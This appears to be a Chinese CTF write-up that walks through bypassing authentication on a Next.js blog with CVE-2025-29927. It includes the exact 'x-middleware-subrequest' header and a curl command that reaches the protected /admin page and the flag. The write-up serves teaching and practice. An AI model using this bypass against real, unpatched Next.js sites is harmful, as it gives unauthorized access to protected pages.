# nextgen-blog

> rk 写了个 Blog，但是他 **搁置了这个项目很久** 最近才想起来要部署，你看看他部署的 Blog 有什么问题？

## 解题思路

打开网页，点击右上角的 Admin 可发现没反应:

![](images/Screenshot_20250428_083206.png)

利用 DevTools 可以看到该标签链接至 `/admin`:

![](images/Screenshot_20250428_083314.png)

使用 `curl --head http://$address/admin` 可以看到被 307 重定向至 `/`:

![](images/Screenshot_20250428_083611.png)

可猜测此处由于没有通过 `admin` 认证之类的原因重定向了。

使用 *Wappalyzer* 可以检测到本应用使用 Next.js 框架编写:

![](images/Screenshot_20250428_082253.png)

有关注最近漏洞新闻的应该知道近期报告出 Next.js 存在 Middleware 绕过的漏洞 [CVE-2025-29927](https://nvd.nist.gov/vuln/detail/CVE-2025-29927)，而用户认证也通常在 Middleware 中进行，又由题目中提到的 *搁置了这个项目很久*，可猜测此处存在 Middleware 绕过漏洞。

我们可以在 [GitHub Security Advisors](https://github.com/vercel/next.js/security/advisories/GHSA-f82v-jwr5-mffw) 页面中可以看到受影响的版本如下:

![](images/Screenshot_20250428_082538.png)

而前面使用 *Wappalyzer* 检测到的版本为 15.2.2，刚好在受影响的版本范围内，可初步确认此处存在 Middleware 绕过漏洞。

我们可以找到对应相关的 Patch [commit](https://github.com/vercel/next.js/commit/52a078da3884efe6501613c7834a3d02a91676d2)，在 `test/e2e/middleware-general/test/index.test.ts` test case 里面可以看到对应漏洞的利用方法:

![](images/Screenshot_20250428_083040.png)

不难看出来在 HTTP 请求头中加上以下内容即可:

```http
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

我们可以使用以下命令初步确认漏洞情况:

```shell
curl http://$address/admin \
          -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' \
          --head
```

可以发现服务器返回了 200 状态码，可确认漏洞可被利用:

![](images/Screenshot_20250428_084052.png)

去除 HEAD 请求，可以找到返回了 flag:

![](images/Screenshot_20250428_084253.png)

![](images/Screenshot_20250428_084415.png)
